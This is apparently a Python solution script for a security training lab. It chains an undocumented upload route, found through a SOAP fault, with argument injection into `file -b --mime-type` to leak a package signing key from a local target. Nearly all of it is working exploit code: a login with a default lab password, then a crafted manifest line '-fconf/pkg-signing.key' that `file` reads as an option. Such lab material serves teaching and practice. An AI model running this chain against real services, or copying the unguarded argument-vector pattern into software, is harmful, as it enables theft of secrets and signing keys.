#!/usr/bin/env python3
"""Lab 52 solution: read pkg-agent-01's package signing key through a manifest that `file` reads as options.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the legacy PackageVerify SOAP service answers an unknown manifest with a fault that names an upload
route the OpenAPI document leaves out (PUT /api/v2/packages/manifests/{id}). The upload only checks that every line
is a relative path without spaces or '..'; VerifyManifest then runs `file -b --mime-type <lines>` with an argument
vector and no `--`. The line -fconf/pkg-signing.key is an option: `file` reads the names to check from the key
file and answers "cannot open `pks-...'" - the key itself.
Python standard library only.
"""
import argparse
import http.cookiejar
import os
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PACKAGE = "packages/nginx_1.24.0-1_amd64.deb"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


class PackageVerify:
    def __init__(self, base, key):
        status, wsdl = send("GET", f"{base}/soap/PackageVerify?wsdl")
        namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
        if not namespace or "VerifyManifest" not in wsdl:
            fail("no PackageVerify WSDL")
        self.base, self.key, self.ns = base, key, namespace.group(1)

    def call(self, operation, inner=""):
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:p="{self.ns}"><s:Header>'
                    f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen'
                    f"</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password></wsse:UsernameToken>"
                    f"</wsse:Security></s:Header><s:Body><p:{operation}>{inner}</p:{operation}></s:Body></s:Envelope>")
        return send("POST", f"{self.base}/soap/PackageVerify", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.ns}/{operation}"'})

    def verify(self, manifest_id):
        return self.call("VerifyManifest", f"<manifestId>{manifest_id}</manifestId>")


def upload(base, key, manifest_id, lines):
    status, text = send("PUT", f"{base}/api/v2/packages/manifests/{manifest_id}", ("\n".join(lines) + "\n").encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "text/plain"})
    if status != 200:
        fail(f"the manifest upload was refused ({status}): {text}")
    return text


def items(text, name):
    block = re.search(rf"<{name}>(.*?)</{name}>", text, re.S)
    return re.findall(r"<item>(.*?)</item>", block.group(1), re.S) if block else []


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    service = PackageVerify(base, key)

    # 1. The service works: a seeded manifest is verified, and the reply names the signing key file.
    status, text = service.verify("MF-1001")
    key_file = re.search(r"<signingKeyFile>([^<]+)</signingKeyFile>", text)
    if status != 200 or "<verified>true</verified>" not in text or not key_file:
        fail(f"VerifyManifest(MF-1001) failed ({status})")
    print(f"[+] VerifyManifest(MF-1001): verified, signing key file {key_file.group(1)}")

    # 2. The way in: an unknown manifest faults with the upload route, which the OpenAPI document leaves out.
    manifest_id = f"MF-{secrets.randbelow(9000) + 1000}"
    while "<verified>" in service.verify(manifest_id)[1]:
        manifest_id = f"MF-{secrets.randbelow(9000) + 1000}"
    status, fault = service.verify(manifest_id)
    route = re.search(r"PUT (/api/v2/packages/manifests/\{id\})", fault)
    if status != 500 or not route:
        fail(f"expected a fault naming the upload route for {manifest_id} ({status})")
    print(f"[+] VerifyManifest({manifest_id}) fault: upload with PUT {route.group(1)}")

    # 3. Upload a manifest whose second line is an option of `file`, then verify it.
    lines = [PACKAGE, "-f" + key_file.group(1)]
    upload(base, key, manifest_id, lines)
    print(f"[+] PUT /api/v2/packages/manifests/{manifest_id}: {lines}")
    status, text = service.verify(manifest_id)
    if status != 200:
        fail(f"VerifyManifest({manifest_id}) failed ({status})")
    results = items(text, "results")
    for line in results:
        print(f"    {line}")
    found = next((m.group(1) for line in results for m in [re.search(r"(pks-[0-9a-f]{24})", line)] if m), None)
    if not found:
        fail("the verification did not return the key")
    print(f"[+] package signing key of pkg-agent-01: {found}")


if __name__ == "__main__":
    main()
